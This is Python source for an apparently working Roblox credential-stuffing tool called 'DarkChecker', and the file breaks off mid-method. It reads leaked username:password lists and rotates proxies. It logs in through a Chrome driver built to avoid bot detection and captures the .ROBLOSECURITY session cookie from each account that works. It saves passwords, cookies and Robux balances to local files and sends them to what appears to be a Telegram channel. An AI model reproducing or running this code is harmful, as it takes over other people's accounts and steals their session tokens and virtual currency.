
import os
import sys
import json
import time
import random
import threading
import queue
import logging
import subprocess
import re
import platform
from datetime import datetime
from typing import Dict, List, Optional, Tuple, Any
from enum import Enum
from dataclasses import dataclass, field

_wake_stop = threading.Event()

def _keep_awake():
    system = platform.system()
    while not _wake_stop.is_set():
        try:
            if system == "Windows":
                import ctypes
                ES_CONTINUOUS        = 0x80000000
                ES_SYSTEM_REQUIRED   = 0x00000001
                ES_DISPLAY_REQUIRED  = 0x00000002
                ctypes.windll.kernel32.SetThreadExecutionState(
                    ES_CONTINUOUS | ES_SYSTEM_REQUIRED | ES_DISPLAY_REQUIRED
                )
            elif system == "Darwin":
                subprocess.Popen(
                    ["caffeinate", "-dims"],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL
                )
                _wake_stop.wait(timeout=25)
                continue
            elif system == "Linux":
                subprocess.run(
                    ["xdg-screensaver", "reset"],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL
                )
                try:
                    subprocess.run(
                        ["systemctl", "mask", "sleep.target",
                         "suspend.target", "hibernate.target",
                         "hybrid-sleep.target"],
                        stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL,
                        timeout=3
                    )
                except Exception:
                    pass
        except Exception:
            pass
        _wake_stop.wait(timeout=25)

def _start_wake_lock():
    t = threading.Thread(target=_keep_awake, daemon=True)
    t.start()
    return t

def _stop_wake_lock():
    _wake_stop.set()
    if platform.system() == "Windows":
        try:
            import ctypes
            ctypes.windll.kernel32.SetThreadExecutionState(0x80000000)
        except Exception:
            pass

W  = "\033[0m"
R  = "\033[1;31m"
G  = "\033[92m"
Y  = "\033[93m"
C  = "\033[96m"
M  = "\033[95m"
GR = "\033[37m"
WH = "\033[97m"
B  = "\033[1m"

def p(t="", end="\n"):
    try:
        print(t, end=end, flush=True)
    except UnicodeEncodeError:
        print(t.encode("ascii", "ignore").decode(), end=end, flush=True)

def div(w=65, ch="═"):
    return ch * w

def box_top(title="", w=65, col=C):
    if title:
        pad = w - len(title) - 4
        lp  = pad // 2
        rp  = pad - lp
        p(f"  {col}╔{div(w)}╗{W}")
        p(f"  {col}║{W}{' ' * lp}{B}{WH} {title} {W}{' ' * rp}{col}║{W}")
        p(f"  {col}╠{div(w)}╣{W}")
    else:
        p(f"  {col}╔{div(w)}╗{W}")

def box_row(left_lbl, left_val, right_lbl=None, right_val=None, w=65, col=C, lc=WH, vc=G):
    if right_lbl is not None:
        half    = (w - 3) // 2
        l_text  = f"  {GR}{left_lbl:<14}{W} {vc}{left_val}{W}"
        r_text  = f"  {GR}{right_lbl:<14}{W} {vc}{right_val}{W}"
        l_raw   = f"  {left_lbl:<14} {left_val}"
        r_raw   = f"  {right_lbl:<14} {right_val}"
        l_pad   = max(0, half - len(l_raw))
        r_pad   = max(0, half - len(r_raw))
        p(f"  {col}║{W}{l_text}{' ' * l_pad} {col}│{W}{r_text}{' ' * r_pad} {col}║{W}")
    else:
        text    = f"  {GR}{left_lbl:<16}{W} {vc}{left_val}{W}"
        raw_len = 2 + len(left_lbl) + 2 + len(str(left_val))
        pad     = max(0, w - raw_len - 2)
        p(f"  {col}║{W}{text}{' ' * pad}{col}║{W}")

def box_sep(w=65, col=C):
    p(f"  {col}╠{div(w, '─')}╣{W}")

def box_bot(w=65, col=C):
    p(f"  {col}╚{div(w)}╝{W}")

def box_line(text, w=65, col=C, tc=WH):
    raw = re.sub(r"\033\[[0-9;]*m", "", text)
    pad = max(0, w - len(raw) - 2)
    p(f"  {col}║{W} {tc}{text}{W}{' ' * pad}{col}║{W}")

def bar(pct, w=30):
    filled = int(pct / 100 * w)
    return f"{G}{'█' * filled}{GR}{'░' * (w - filled)}{W}"

def install_dependencies():

    print("[+] Checking dependencies...")

    packages = {
        "selenium": "selenium",
        "requests": "requests",
        "undetected_chromedriver": "undetected-chromedriver",
        "webdriver_manager": "webdriver-manager"
    }

    missing = []

    for module_name, pip_name in packages.items():
        try:
            __import__(module_name)
        except ImportError:
            missing.append(pip_name)

    if missing:
        print(f"[-] Installing: {', '.join(missing)}")

        try:
            subprocess.check_call([
                sys.executable,
                "-m",
                "pip",
                "install",
                *missing
            ])

            print("[+] Dependencies installed successfully!")

        except Exception as e:
            print(f"[-] Installation error: {e}")
            sys.exit(1)

    print("[+] All dependencies ready!")


# Install checker
install_dependencies()

# Imports
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.chrome.service import Service
from selenium.common.exceptions import (
    TimeoutException,
    NoSuchElementException,
    WebDriverException,
    ElementNotInteractableException,
    ElementClickInterceptedException,
    StaleElementReferenceException
)

import undetected_chromedriver as uc
from webdriver_manager.chrome import ChromeDriverManager
import requests
from requests.exceptions import ProxyError, ConnectTimeout


class Account:
    username: str
    password: str
    status: str = "unchecked"
    robux: int = 0
    premium: bool = False
    friends: int = 0
    cookies: Optional[Dict] = None
    proxy_used: Optional[str] = None
    verification_time: float = 0.0
    message: str = ""
    user_id: str = ""
    display_name: str = ""
    profile_url: str = ""
    avatar_url: str = ""
    description: str = ""
    account_age: str = ""
    join_date: str = ""
    followers: int = 0
    following: int = 0
    badges: int = 0
    groups: List[Dict] = field(default_factory=list)
    groups_count: int = 0
    top_groups: str = ""
    collectibles: int = 0
    wearing_items: List[str] = field(default_factory=list)
    account_banned: bool = False

class VerificationMode(Enum):
    NORMAL = "normal"
    HEADLESS = "headless"
    STEALTH = "stealth"
    RAPID = "rapid"

class ProxyManager:

    def __init__(self):
        self.proxies = []
        self.active_proxies = []
        self.failed_proxies = []
        self.last_use = {}
        self.success_count = {}
        self.fail_count = {}

    def load_proxies(self, file_path: str):

        try:
            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f:
                    line = line.strip()
                    if line and not line.startswith('#'):
                        self.proxies.append(line)

            p(f"  {G}[+]{W} {len(self.proxies):,} proxies loaded")
            self.active_proxies = self.proxies.copy()
            return True

        except Exception as e:
            print(f"[-] Error loading proxies: {e}")
            return False

    def get_proxy(self):

        if not self.active_proxies:
            return None

        valid_proxies = []
        now = time.time()

        for proxy in self.active_proxies:
            last_fail = self.last_use.get(f"{proxy}_fail", 0)
            if now - last_fail > 300:
                valid_proxies.append(proxy)

        if not valid_proxies:
            valid_proxies = self.active_proxies.copy()

        return random.choice(valid_proxies) if valid_proxies else None

    def report_success(self, proxy: str):

        self.success_count[proxy] = self.success_count.get(proxy, 0) + 1
        self.last_use[proxy] = time.time()

    def report_failure(self, proxy: str):

        self.fail_count[proxy] = self.fail_count.get(proxy, 0) + 1
        self.last_use[f"{proxy}_fail"] = time.time()

        success = self.success_count.get(proxy, 0)
        failures = self.fail_count.get(proxy, 0)
        total = success + failures

        if total >= 3 and failures >= total * 0.7:
            if proxy in self.active_proxies:
                self.active_proxies.remove(proxy)
                self.failed_proxies.append(proxy)

class DriverManager:

    def __init__(self):
        self.active_drivers = {}
        self.usage_count = {}
        self.max_uses_per_driver = 30

    def create_driver(self, mode: VerificationMode, proxy: str = None, worker_id: int = 0):

        try:
            options = Options()

            base_args = [
                "--disable-blink-features=AutomationControlled",
                "--disable-dev-shm-usage",
                "--no-sandbox",
                "--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
                "--log-level=3",
            ]

            if mode == VerificationMode.HEADLESS:
                base_args.append("--headless=new")
                base_args.append("--disable-gpu")
                base_args.append("--window-size=1920,1080")
            elif mode == VerificationMode.STEALTH:
                base_args.extend([
                    "--disable-web-security",
                    "--allow-running-insecure-content",
                    "--disable-features=IsolateOrigins,site-per-process",
                ])
                options.add_experimental_option("excludeSwitches", ["enable-automation"])
                options.add_experimental_option('useAutomationExtension', False)

            for arg in base_args:
                options.add_argument(arg)

            if proxy:
                options.add_argument(f'--proxy-server={proxy}')

            prefs = {
                "credentials_enable_service": False,
                "profile.password_manager_enabled": False,
                "profile.default_content_setting_values.notifications": 2,
                "intl.accept_languages": "en-US,en",
            }
            options.add_experimental_option("prefs", prefs)

            if mode == VerificationMode.STEALTH:
                driver = uc.Chrome(options=options)
            else:
                driver = webdriver.Chrome(options=options)

            timeout = 10 if mode == VerificationMode.RAPID else 20
            driver.set_page_load_timeout(timeout)
            driver.set_script_timeout(timeout)

            driver_id = f"worker_{worker_id}"
            self.active_drivers[driver_id] = driver
            self.usage_count[driver_id] = 1

            return driver

        except Exception as e:
            print(f"[-] Error creating driver: {e}")
            return None

    def cleanup_drivers(self):

        for driver_id, driver in self.active_drivers.items():
            try:
                driver.quit()
            except:
                pass

        self.active_drivers.clear()
        self.usage_count.clear()

class RobloxAPILookup:

    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })

    def parse_date(self, date_str):

        if not date_str:
            return "Unknown Date"
        formats = ["%Y-%m-%dT%H:%M:%S.%fZ", "%Y-%m-%dT%H:%M:%SZ"]
        for fmt in formats:
            try:
                return datetime.strptime(date_str, fmt).strftime("%Y-%m-%d %H:%M:%S")
            except ValueError:
                continue
        return "Unknown Date"

    def calculate_account_age(self, created_date):

        try:
            if created_date == "Unknown Date":
                return "Unknown"

            for fmt in ["%Y-%m-%d %H:%M:%S", "%Y-%m-%d"]:
                try:
                    join_date = datetime.strptime(created_date, fmt)
                    break
                except ValueError:
                    continue
            else:
                return "Unknown"

            current_date = datetime.now()
            days = (current_date - join_date).days
            years = days // 365
            months = (days % 365) // 30
            remaining_days = (days % 365) % 30

            age_parts = []
            if years > 0:
                age_parts.append(f"{years}y")
            if months > 0:
                age_parts.append(f"{months}m")
            if remaining_days > 0 or (years == 0 and months == 0):
                age_parts.append(f"{remaining_days}d")

            return f"{' '.join(age_parts)} ({days} days)"
        except:
            return "Unknown"

    def get_user_id(self, username):

        try:
            url = "https://users.roblox.com/v1/usernames/users"
            payload = {"usernames": [username], "excludeBannedUsers": False}
            response = self.session.post(url, json=payload, timeout=10)
            response.raise_for_status()
            data = response.json().get("data", [])
            if data and len(data) > 0:
                return data[0].get("id")
            return None
        except Exception:
            return None

    def get_user_info(self, user_id):

        try:
            response = self.session.get(f"https://users.roblox.com/v1/users/{user_id}", timeout=10)
            response.raise_for_status()
            return response.json()
        except Exception:
            return None

    def get_robux_balance(self, user_id, cookie):

        try:
            url = f"https://economy.roblox.com/v1/users/{user_id}/currency"
            headers = {'Cookie': f'.ROBLOSECURITY={cookie}'}
            response = self.session.get(url, headers=headers, timeout=10)
            if response.status_code == 200:
                return response.json().get("robux", 0)
            return 0
        except Exception:
            return 0

    def check_premium_status(self, user_id, cookie):

        try:

            url = "https://premiumfeatures.roblox.com/v1/user/premium"
            headers = {'Cookie': f'.ROBLOSECURITY={cookie}'}
            response = self.session.get(url, headers=headers, timeout=10)
            if response.status_code == 200:
                data = response.json()
                return data.get("isPremium", False)

            url = "https://users.roblox.com/v1/users/authenticated"
            response = self.session.get(url, headers=headers, timeout=10)
            if response.status_code == 200:
                data = response.json()
                return data.get("premium", False)

            return False
        except Exception:
            return False

    def get_friend_count(self, user_id):

        try:
            response = self.session.get(f"https://friends.roblox.com/v1/users/{user_id}/friends/count", timeout=10)
            return response.json().get("count", 0)
        except:
            return 0

    def get_follower_count(self, user_id):

        try:
            response = self.session.get(f"https://friends.roblox.com/v1/users/{user_id}/followers/count", timeout=10)
            return response.json().get("count", 0)
        except:
            return 0

    def get_following_count(self, user_id):

        try:
            response = self.session.get(f"https://friends.roblox.com/v1/users/{user_id}/followings/count", timeout=10)
            return response.json().get("count", 0)
        except:
            return 0

    def get_badge_count(self, user_id):

        try:
            response = self.session.get(f"https://badges.roblox.com/v1/users/{user_id}/badges?limit=100", timeout=10)
            data = response.json()
            return len(data.get("data", []))
        except:
            return 0

    def get_groups_info(self, user_id):

        try:
            response = self.session.get(f"https://groups.roblox.com/v1/users/{user_id}/groups/roles", timeout=10)
            data = response.json()
            groups_data = data.get("data", [])

            groups_list = []
            top_groups = []

            for group in groups_data[:3]:
                group_data = group.get('group', {})
                group_name = group_data.get('name', 'Unknown')
                role_data = group.get('role', {})
                group_role = role_data.get('name', 'Member')
                group_id = group_data.get('id', '')
                top_groups.append(f"{group_name} ({group_role})")
                groups_list.append({
                    'name': group_name,
                    'role': group_role,
                    'id': group_id
                })

            groups_display = ", ".join(top_groups) if top_groups else "None"
            if len(groups_data) > 3:
                groups_display += f" and {len(groups_data) - 3} more..."

            return {
                'count': len(groups_data),
                'top_groups': groups_display,
                'groups_list': groups_list
            }
        except:
            return {'count': 0, 'top_groups': 'None', 'groups_list': []}

    def get_collectibles_count(self, user_id):

        try:
            response = self.session.get(f"https://inventory.roblox.com/v1/users/{user_id}/assets/collectibles?limit=1", timeout=10)
            return response.json().get("total", 0)
        except:
            return 0

    def get_avatar_url(self, user_id):

        try:
            response = self.session.get(f"https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds={user_id}&size=420x420&format=Png&isCircular=false", timeout=10)
            data = response.json()
            if data.get("data") and len(data["data"]) > 0:
                return data["data"][0].get("imageUrl", "N/A")
            return "N/A"
        except:
            return "N/A"

    def get_wearing_items(self, user_id):

        try:
            response = self.session.get(
                f'https://avatar.roblox.com/v1/users/{user_id}/avatar',
                timeout=10
            )

            if response.status_code == 200:
                data = response.json()
                item_names = []

                if 'assets' in data:
                    for asset in data.get('assets', []):
                        asset_id = asset.get('id')
                        if asset_id:
                            item_name = self.get_item_name_fast(asset_id)
                            if item_name:
                                item_names.append(item_name)
                            else:
                                item_names.append(f"Item_{asset_id}")

                return item_names

            return []
        except Exception:
            return []

    def get_item_name_fast(self, asset_id):

        try:
            response = self.session.get(
                f'https://catalog.roblox.com/v1/assets/{asset_id}/details',
                timeout=5
            )

            if response.status_code == 200:
                data = response.json()
                return data.get('Name', f'Item_{asset_id}')

            response = self.session.get(
                f'https://economy.roblox.com/v2/assets/{asset_id}/details',
                timeout=5
            )

            if response.status_code == 200:
                data = response.json()
                return data.get('Name', f'Item_{asset_id}')

            return None
        except Exception:
            return None

    def get_full_account_info(self, username: str, cookie: str = None, user_id: str = None) -> Optional[Dict]:

        try:
            if not user_id:
                user_id = self.get_user_id(username)
                if not user_id:
                    return None

            profile = self.get_user_info(user_id)
            if not profile:
                return None

            friends = self.get_friend_count(user_id)
            followers = self.get_follower_count(user_id)
            following = self.get_following_count(user_id)
            badges = self.get_badge_count(user_id)
            groups_info = self.get_groups_info(user_id)
            collectibles = self.get_collectibles_count(user_id)
            avatar_url = self.get_avatar_url(user_id)
            wearing_items = self.get_wearing_items(user_id)

            robux = 0
            premium = False
            if cookie:
                robux = self.get_robux_balance(user_id, cookie)
                premium = self.check_premium_status(user_id, cookie)

            join_date = self.parse_date(profile.get("created"))

            description = profile.get("description", "N/A")
            if description != "N/A" and len(description) > 100:
                description = description[:100] + "..."

            return {
                "user_id": str(user_id),
                "display_name": profile.get("displayName", "N/A"),
                "profile_url": f"https://www.roblox.com/users/{user_id}/profile",
                "avatar_url": avatar_url,
                "description": description,
                "account_banned": profile.get("isBanned", False),
                "join_date": join_date,
                "account_age": self.calculate_account_age(join_date),
                "friends": friends,
                "followers": followers,
                "following": following,
                "badges": badges,
                "groups_count": groups_info['count'],
                "top_groups": groups_info['top_groups'],
                "groups_list": groups_info['groups_list'],
                "collectibles": collectibles,
                "wearing_items": wearing_items,
                "wearing_items_count": len(wearing_items),
                "robux": robux,
                "premium": premium
            }
        except Exception:
            return None

class DarkChecker:

    def __init__(self):
        self.accounts: List[Account] = []
        self.proxy_manager = ProxyManager()
        self.driver_manager = DriverManager()
        self.api_lookup = RobloxAPILookup()

        self.mode = VerificationMode.NORMAL
        self.min_delay = 5.0
        self.max_delay = 10.0
        self.max_workers = 2
        self.max_accounts_per_test = 999999

        self.running = True
        self.paused = False
        self.lock = threading.Lock()
        self.file_lock = threading.Lock()
        self.combo_file = ""

        self.recent_results = []

        self.stats = {
            'total': 0,
            'verified': 0,
            'valid': 0,
            'wrong_password': 0,
            'captcha': 0,
            'rate_limit': 0,
            'timeout': 0,
            'blocked': 0,
            'driver_error': 0,
            'other_errors': 0,
            'start_time': time.time(),
            'hits_per_minute': 0,
            'average_speed': 0,
            'premium_accounts': 0,
            'total_robux': 0,
            'highest_robux': 0,
            'highest_robux_user': '',
        }

        self.setup_logging()

    def setup_logging(self):

        logging.basicConfig(
            level=logging.INFO,
            format='%(asctime)s - %(levelname)s - %(message)s',
            handlers=[
                logging.FileHandler(f'DARK_checker_{datetime.now().strftime("%Y%m%d_%H%M%S")}.log'),
            ]
        )
        self.logger = logging.getLogger(__name__)

    def load_accounts(self, file_path: str):
        self.combo_file = file_path
        try:
            loaded_accounts = 0
            with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
                for line in f:
                    line = line.strip()
                    if ':' in line:
                        parts = line.split(':', 1)
                        if len(parts) == 2:
                            username, password = parts
                            if username and password:
                                self.accounts.append(Account(
                                    username=username.strip(),
                                    password=password.strip()
                                ))
                                loaded_accounts += 1

            self.stats['total'] = len(self.accounts)
            print(f"\n[+] {loaded_accounts} accounts loaded")
            if self.accounts:
                p(f"  {GR}[*]{W} First: {self.accounts[0].username}")
            return True

        except Exception as e:
            p(f"  {R}[!]{W} Error loading: {e}")
            return False

    def remove_from_file(self, account: Account):
        try:
            combo_line = f"{account.username}:{account.password}"
            with self.file_lock:
                with open(self.combo_file, 'r', encoding='utf-8', errors='ignore') as f:
                    lines = f.readlines()
                remaining = [l for l in lines if l.strip() != combo_line]
                with open(self.combo_file, 'w', encoding='utf-8') as f:
                    f.writelines(remaining)
        except Exception:
            pass

    def load_proxies(self, file_path: str):

        return self.proxy_manager.load_proxies(file_path)

    def check_execution(self):

        with self.lock:
            if not self.running:
                return False
            while self.paused and self.running:
                time.sleep(0.5)
            return self.running

    def get_cookie_from_driver(self, driver) -> Optional[str]:

        try:
            cookies = driver.get_cookies()
            for cookie in cookies:
                if cookie.get('name') == '.ROBLOSECURITY':
                    return cookie.get('value')
            return None
        except Exception:
            return None

    def process_valid_account(self, driver, account: Account):

        try:

            cookie = self.get_cookie_from_driver(driver)

            user_id = self.api_lookup.get_user_id(account.username)
            account.user_id = user_id if user_id else ""

            lookup_info = self.api_lookup.get_full_account_info(account.username, cookie, user_id)
            if lookup_info:
                account.user_id = lookup_info.get('user_id', '')
                account.display_name = lookup_info.get('display_name', '')
                account.profile_url = lookup_info.get('profile_url', '')
                account.avatar_url = lookup_info.get('avatar_url', '')
                account.description = lookup_info.get('description', '')
                account.account_age = lookup_info.get('account_age', '')
                account.join_date = lookup_info.get('join_date', '')
                account.friends = lookup_info.get('friends', 0)
                account.followers = lookup_info.get('followers', 0)
                account.following = lookup_info.get('following', 0)
                account.badges = lookup_info.get('badges', 0)
                account.groups_count = lookup_info.get('groups_count', 0)
                account.top_groups = lookup_info.get('top_groups', '')
                account.groups = lookup_info.get('groups_list', [])
                account.collectibles = lookup_info.get('collectibles', 0)
                account.wearing_items = lookup_info.get('wearing_items', [])
                account.account_banned = lookup_info.get('account_banned', False)
                account.robux = lookup_info.get('robux', 0)
                account.premium = lookup_info.get('premium', False)

            if cookie:
                account.cookies = {'.ROBLOSECURITY': cookie}

            if account.premium:
                self.stats['premium_accounts'] += 1

            if account.robux > 0:
                self.stats['total_robux'] += account.robux
                if account.robux > self.stats.get('highest_robux', 0):
                    self.stats['highest_robux']      = account.robux
                    self.stats['highest_robux_user'] = account.username

            self.save_hit(account)

        except Exception as e:
            self.logger.error(f"Error processing valid account: {e}")

    def save_hit(self, account: Account):

        try:

            with open('valid_result.txt', 'a', encoding='utf-8') as f:
                f.write("=" * 80 + "\n")
                f.write(f"USERNAME: {account.username}\n")
                f.write(f"PASSWORD: {account.password}\n")
                f.write(f"USER ID: {account.user_id}\n")
                f.write(f"DISPLAY NAME: {account.display_name}\n")
                f.write(f"PROFILE URL: {account.profile_url}\n")
                f.write(f"AVATAR URL: {account.avatar_url}\n")
                f.write(f"ACCOUNT STATUS: {'BANNED' if account.account_banned else 'ACTIVE'}\n")
                f.write(f"PREMIUM: {'YES' if account.premium else 'NO'}\n")
                f.write(f"ROBUX: {account.robux:,}\n")
                f.write(f"ACCOUNT AGE: {account.account_age}\n")
                f.write(f"JOIN DATE: {account.join_date}\n")
                f.write(f"FRIENDS: {account.friends}\n")
                f.write(f"FOLLOWERS: {account.followers}\n")
                f.write(f"FOLLOWING: {account.following}\n")
                f.write(f"BADGES: {account.badges}\n")
                f.write(f"GROUPS: {account.groups_count}\n")
                f.write(f"TOP GROUPS: {account.top_groups}\n")
                f.write(f"COLLECTIBLES: {account.collectibles}\n")
                f.write(f"DESCRIPTION: {account.description}\n")
                f.write("\n--- WEARING ITEMS ---\n")
                if account.wearing_items:
                    for i, item in enumerate(account.wearing_items[:20], 1):
                        f.write(f"  {i}. {item}\n")
                    if len(account.wearing_items) > 20:
                        f.write(f"  ... and {len(account.wearing_items) - 20} more items\n")
                else:
                    f.write("  No items currently wearing\n")
                f.write("CHECK BY: @nixzlls\n")
                f.write("=" * 80 + "\n\n")

            if account.cookies and '.ROBLOSECURITY' in account.cookies:
                with open('cookie_result.txt', 'a', encoding='utf-8') as f:
                    cookie_value = account.cookies['.ROBLOSECURITY']
                    premium_flag = "PREMIUM" if account.premium else "NORMAL"
                    f.write(f"{account.username}:{account.password}|{cookie_value}|{account.robux}|{premium_flag}|@nixzlls\n")

            premium_tag = " [PREMIUM]" if account.premium else ""
            robux_tag = f" | {account.robux:,}" if account.robux > 0 else ""
            self.recent_results.append(('HIT', account.username, f"{robux_tag}{premium_tag}", account.status))

            cookie_val     = account.cookies.get('.ROBLOSECURITY', 'N/A') if account.cookies else 'N/A'

            wearing_lines = ""
            if account.wearing_items:
                for i, item in enumerate(account.wearing_items[:10], 1):
                    wearing_lines += f"  {i}. {item}\n"
                if len(account.wearing_items) > 10:
                    wearing_lines += f"  ... and {len(account.wearing_items) - 10} more\n"
            else:
                wearing_lines = "  None\n"

            if account.premium:
                hit_tag = "🌟 PREMIUM HIT"
            elif account.robux > 0:
                hit_tag = "💰 HIT WITH ROBUX"
            else:
                hit_tag = "✅ HIT"

            tg_msg = (
                f"<b>{hit_tag}</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"<b>USERNAME:</b> <code>{account.username}</code>\n"
                f"<b>PASSWORD:</b> <code>{account.password}</code>\n"
                f"<b>USER ID:</b> {account.user_id or 'N/A'}\n"
                f"<b>DISPLAY NAME:</b> {account.display_name or 'N/A'}\n"
                f"<b>PROFILE:</b> {account.profile_url or 'N/A'}\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"<b>STATUS:</b> {'BANNED' if account.account_banned else 'ACTIVE'}\n"
                f"<b>PREMIUM:</b> {'YES ★' if account.premium else 'No'}\n"
                f"<b>ROBUX:</b> {account.robux:,}\n"
                f"<b>ACCOUNT AGE:</b> {account.account_age or 'N/A'}\n"
                f"<b>JOIN DATE:</b> {account.join_date or 'N/A'}\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"<b>FRIENDS:</b> {account.friends}  <b>FOLLOWERS:</b> {account.followers}  <b>FOLLOWING:</b> {account.following}\n"
                f"<b>BADGES:</b> {account.badges}  <b>GROUPS:</b> {account.groups_count}  <b>COLLECTIBLES:</b> {account.collectibles}\n"
                f"<b>TOP GROUPS:</b> {account.top_groups or 'None'}\n"
                f"<b>DESCRIPTION:</b> {(account.description or '')[:100]}\n"
                f"<b>WEARING:</b>\n{wearing_lines}"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"<b>COOKIE:</b>\n<code>{cookie_val}</code>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"<i>CHECK BY: @nixzlls</i>"
            )

            if len(tg_msg) > 4096:
                tg_msg = tg_msg[:4050] + f"\n...(truncated)\n\n<i>CHECK BY: @nixzlls</i>"

            send_telegram(tg_msg)
            send_channel(tg_msg)

        except Exception as e:
            self.logger.error(f"Error saving hit: {e}")

    def verify_account(self, account: Account, worker_id: int = 0) -> Account:

        driver = None
        proxy = None
        start_time = time.time()

        if not self.check_execution():
            account.status = "cancelled"
            account.message = "Cancelled by user"
            return account

        try:
            proxy = self.proxy_manager.get_proxy()
            driver = self.driver_manager.create_driver(self.mode, proxy, worker_id)
            if not driver:
                account.status = "driver_error"
                account.message = "Failed to create driver"
                return account

            time.sleep(random.uniform(1, 2))

            try:
                driver.get("https://www.roblox.com/login")
                WebDriverWait(driver, 20).until(
                    lambda d: any([
                        len(d.find_elements(By.ID, "login-username")) > 0,
                        len(d.find_elements(By.NAME, "username")) > 0,
                        len(d.find_elements(By.CSS_SELECTOR, "input[type='text']")) > 0,
                        len(d.find_elements(By.CSS_SELECTOR, "input[autocomplete='username']")) > 0,
                    ])
                )
            except TimeoutException:
                account.status = "timeout"
                account.message = "Login page timeout"
                return account

            time.sleep(random.uniform(0.5, 1.0))

            try:
                username_selectors = [
                    (By.ID, "login-username"),
                    (By.NAME, "username"),
                    (By.CSS_SELECTOR, "input[autocomplete='username']"),
                    (By.CSS_SELECTOR, "input[type='text']"),
                ]
                username_field = None
                for by, sel in username_selectors:
                    try:
                        el = WebDriverWait(driver, 5).until(EC.element_to_be_clickable((by, sel)))
                        username_field = el
                        break
                    except Exception:
                        continue
                if not username_field:
                    account.status = "element_error"
                    account.message = "Username field not found"
                    return account

                try:
                    driver.execute_script("arguments[0].scrollIntoView(true);", username_field)
                    time.sleep(0.15)
                    username_field.click()
                    username_field.clear()
                    for char in account.username:
                        username_field.send_keys(char)
                        time.sleep(random.uniform(0.03, 0.06))
                except Exception:
                    try:
                        username_field = driver.find_element(By.ID, "login-username")
                        username_field.clear()
                        username_field.send_keys(account.username)
                    except Exception:
                        account.status = "element_error"
                        account.message = "Element stale, page reloaded"
                        return account

                time.sleep(random.uniform(0.25, 0.5))

                password_selectors = [
                    (By.ID, "login-password"),
                    (By.NAME, "password"),
                    (By.CSS_SELECTOR, "input[type='password']"),
                    (By.CSS_SELECTOR, "input[autocomplete='current-password']"),
                ]
                password_field = None
                for by, sel in password_selectors:
                    try:
                        el = WebDriverWait(driver, 5).until(EC.element_to_be_clickable((by, sel)))
                        password_field = el
                        break
                    except Exception:
                        continue
                if not password_field:
                    account.status = "element_error"
                    account.message = "Password field not found"
                    return account

                try:
                    for char in account.password:
                        password_field.send_keys(char)
                        time.sleep(random.uniform(0.03, 0.06))
                except Exception:
                    try:
                        password_field = driver.find_element(By.ID, "login-password")
                        password_field.send_keys(account.password)
                    except Exception:
                        account.status = "element_error"
                        account.message = "Element stale on password"
                        return account

                time.sleep(random.uniform(0.3, 0.5))

                button_selectors = [
                    (By.ID, "login-button"),
                    (By.CSS_SELECTOR, "button[type='submit']"),
                    (By.XPATH, "//button[contains(text(),'Log In') or contains(text(),'Login') or contains(text(),'Sign In')]"),
                    (By.CSS_SELECTOR, ".btn-primary-md"),
                ]
                login_button = None
                for by, sel in button_selectors:
                    try:
                        el = WebDriverWait(driver, 5).until(EC.element_to_be_clickable((by, sel)))
                        login_button = el
                        break
                    except Exception:
                        continue
                if not login_button:
                    account.status = "element_error"
                    account.message = "Login button not found"
                    return account

                driver.execute_script("arguments[0].click();", login_button)

            except Exception as e:
                account.status = "element_error"
                account.message = f"Element: {str(e)[:50]}"
                return account

            wait_time = 0
            max_wait = 20

            while wait_time < max_wait and self.check_execution():
                time.sleep(1)
                wait_time += 1

                status, msg = self.analyze_result(driver, wait_time)

                if status != "checking":
                    account.status = status
                    account.message = msg
                    account.verification_time = time.time() - start_time
                    account.proxy_used = proxy

                    if proxy:
                        if status == "valid":
                            self.proxy_manager.report_success(proxy)
                        else:
                            self.proxy_manager.report_failure(proxy)

                    break

            if account.status == "valid":
                self.process_valid_account(driver, account)

            return account

        except Exception as e:
            account.status = "error"
            account.message = f"Error: {str(e)[:40]}"
            return account

        finally:
            if driver:
                try:
                    driver.quit()
                except:
                    pass

    def analyze_result(self, driver, elapsed_time: float) -> Tuple[str, str]:

        try:
            url = driver.current_url.lower()

            if "home" in url or "my/" in url or "www.roblox.com/home" in url:
                return "valid", "Login OK"

            try:
                cookie = self.get_cookie_from_driver(driver)
                if cookie:
                    return "valid", "Cookie OK"
            except:
                pass

            try:
                error_selectors = ["#login-form-error", "#password-error", ".alert-danger"]
                for selector in error_selectors:
                    try:
                        elements = driver.find_elements(By.CSS_SELECTOR, selector)
                        for el in elements:
                            if el.is_displayed():
                                text = el.text.lower()
                                if any(word in text for word in ["incorrect", "wrong", "senha incorreta"]):
                                    return "invalid_password", "Wrong password"
                                if any(word in text for word in ["rate limit", "too many"]):
                                    return "rate_limit", "Rate limit"
                            break
                    except:
                        continue
            except:
                pass

            try:
                iframes = driver.find_elements(By.TAG_NAME, "iframe")
                for iframe in iframes:
                    src = iframe.get_attribute("src") or ""
                    if "recaptcha" in src:
                        return "captcha", "CAPTCHA"
            except:
                pass

            if elapsed_time > 15:
                return "timeout", f"Timeout {elapsed_time}s"

            return "checking", f"Waiting {elapsed_time}s"

        except Exception as e:
            return "error", f"Analysis error: {str(e)[:30]}"

    def get_status_symbol(self, status: str) -> str:

        symbols = {
            'valid': '[HIT]',
            'invalid_password': '[WRONG]',
            'captcha': '[CAPTCHA]',
            'rate_limit': '[RATE]',
            'timeout': '[TIMEOUT]',
            'blocked': '[BLOCKED]',
            'driver_error': '[DRIVER]',
            'error': '[ERROR]',
            'cancelled': '[STOPPED]'
        }
        return symbols.get(status, '[?]')

    def update_statistics(self, status: str):

        if not self.check_execution():
            return

